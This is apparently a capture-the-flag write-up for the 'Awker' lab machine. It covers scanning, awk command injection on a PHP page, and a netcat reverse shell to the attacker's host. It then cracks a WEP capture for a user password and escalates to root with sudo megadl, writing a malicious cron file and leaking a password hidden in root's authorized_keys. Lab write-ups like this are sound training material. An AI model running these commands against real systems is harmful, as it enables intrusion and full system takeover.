---
date: 2025-05-07T17:43:51+08:00
title : 'MazeSec-awker'
categories:
  - Target Machine
tags:
  - mazesec
---

```text
$ nmap -sVC -O 192.168.31.117 -p 22,80 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-07 05:49 EDT
Nmap scan report for Awker (192.168.31.117)
Host is up (0.00045s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-title: PHP 8.3.19 - phpinfo()
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:17:1B:25 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

💠 dingtom@192.168.31.187 ~  [5:50:05]
$ feroxbuster -u 'http://192.168.31.117/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip
                                                                                                                                                              404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET     1022l     5293w    86012c http://192.168.31.117/
200      GET     1022l     5293w    86027c http://192.168.31.117/index.php
200      GET      167l      322w     4891c http://192.168.31.117/learning.php
```

访问 http://192.168.31.117/learning.php

![截图 1](assets/001.png)

```text
awk 'BEGIN{system("id")}'
```

![截图 2](assets/002.png)

```text
awk 'BEGIN{system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.31.187 1234 >/tmp/f")}'
(remote) www-data@Awker:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@Awker:/var/www/html$ grep sh /etc/passwd
root:x:0:0:root:/root:/bin/bash
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash

(remote) www-data@Awker:/home/welcome$ ls -la
total 5820
drwxr-xr-x 2 welcome welcome    4096 May  6 07:09 .
drwxr-xr-x 3 root    root       4096 Apr 11 22:27 ..
lrwxrwxrwx 1 root    root          9 May  6 07:03 .bash_history -> /dev/null
-rw-r--r-- 1 welcome welcome     220 Apr 11 22:27 .bash_logout
-rw-r--r-- 1 welcome welcome    3526 Apr 11 22:27 .bashrc
-rw-r--r-- 1 welcome welcome     807 Apr 11 22:27 .profile
-rw-r--r-- 1 root    root    5933201 Oct  9  2022 WEP-capture.pcap
-rw------- 1 welcome welcome      44 May  6 07:03 user.txt

💠 dingtom@192.168.31.187 ~  [6:11:58]
$ sudo aircrack-ng WEP-capture.pcap
                                                                      Aircrack-ng 1.7


                                                        [00:00:00] Tested 60016 keys (got 17273 IVs)

   KB    depth   byte(vote)
    0    0/  1   4D(28160) 24(23808) 58(23552) 44(22528) B7(22528) 94(21760) D2(21504) 00(20992) 39(20992) 71(20992) CE(20992) 0B(20736)
    1    4/ 34   59(21760) E1(21504) 5B(21504) B0(20992) 56(20736) 98(20736) A6(20736) B4(20480) EF(20480) 86(20480) B1(20480) EA(20224)
    2   36/ 45   04(19712) 16(19456) 41(19456) 56(19456) 7B(19456) 7C(19456) 81(19456) E6(19456) F1(19456) F2(19456) 8A(19200) B2(19200)
    3   14/ 40   45(20992) D3(20992) 94(20736) 04(20736) 0F(20480) 58(20480) B2(20480) 00(20480) 1E(20224) 20(20224) 31(20224) 57(20224)
    4    0/  1   59(27648) 6F(23040) 25(22016) 20(21760) 38(21760) 30(21504) 53(21504) 67(21504) 84(21504) DB(21504) E7(21504) 08(20992)

                     KEY FOUND! [ 4D:59:4B:45:59 ] (ASCII: MYKEY )
        Decrypted correctly: 100%

(remote) www-data@Awker:/var/www/html$ su welcome
Password:MYKEY
(remote) welcome@Awker:/var/www/html$ id
uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
```

这个机器禁用了 welcome 用户的 ssh 登录

```text
(remote) welcome@Awker:/home/welcome$ cat user.txt
flag{user-4e9e3333bfeff9fd6a40fca5ce9b05b7}

welcome@Awker:~$ sudo -l
Matching Defaults entries for welcome on Awker:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User welcome may run the following commands on Awker:
    (ALL) NOPASSWD: /usr/bin/megadl

welcome@Awker:~$ sudo /usr/bin/megadl -h
Usage:
  megadl [OPTION…] - download exported files from mega.nz

Help Options:
  -h, --help                  Show help options
  --help-all                  Show all help options

Application Options:
  --path=PATH                 Local directory or file name, to save data to
  --no-progress               Disable progress bar
  --print-names               Print names of downloaded files
  --choose-files              Choose which files to download when downloading folders (interactive)
  --disable-resume            Disable resume when downloading file
  -u, --username=USERNAME     Account username (email)
  -p, --password=PASSWORD     Account password
  --no-ask-password           Never ask interactively for a password
  --reload                    Reload filesystem cache
  --limit-speed=SPEED         Limit transfer speed (KiB/s)
  --proxy=PROXY               Proxy setup string
  --config=PATH               Load configuration from a file
  --ignore-config-file        Disable loading .megarc
  --debug=OPTS                Enable debugging output
  --version                   Show version information
```

代理软件开个局域网代理

![截图 3](assets/003.png)

准备一个有邪恶的定时任务文件上传到 mega 上

```text
(remote) welcome@Awker:/home/welcome$ sudo /usr/bin/megadl --path=/etc/cron.d/evil https://mega.nz/file/o9hHlb6Q#faDk6wwDUGNts7neXu6tv56Y_Niq9eVpZc-anlvLRUY --proxy=http://192.168.31.187:7890
Downloaded evil.txt

(remote) welcome@Awker:/home/welcome$ ls -la /etc/cron.d/evil
-rw-r--r-- 1 root root 33 May  7 10:02 /etc/cron.d/evil
```

这里在公钥还藏了一个密码

```text
(remote) welcome@Awker:/home/welcome$ sudo /usr/bin/megadl --config=/root/.ssh/authorized_keys
ERROR: Failed to open config file: /root/.ssh/authorized_keys: Key file contains line “root:16b02f836fadea32dea19a110e3d588d” which is not a key-value pair, group, or comment

(remote) welcome@Awker:/home/welcome$ su
Password: 16b02f836fadea32dea19a110e3d588d

root@Awker:~# cat root.txt
flag{root-e93a188c288106b24060679d47cc630f}
```
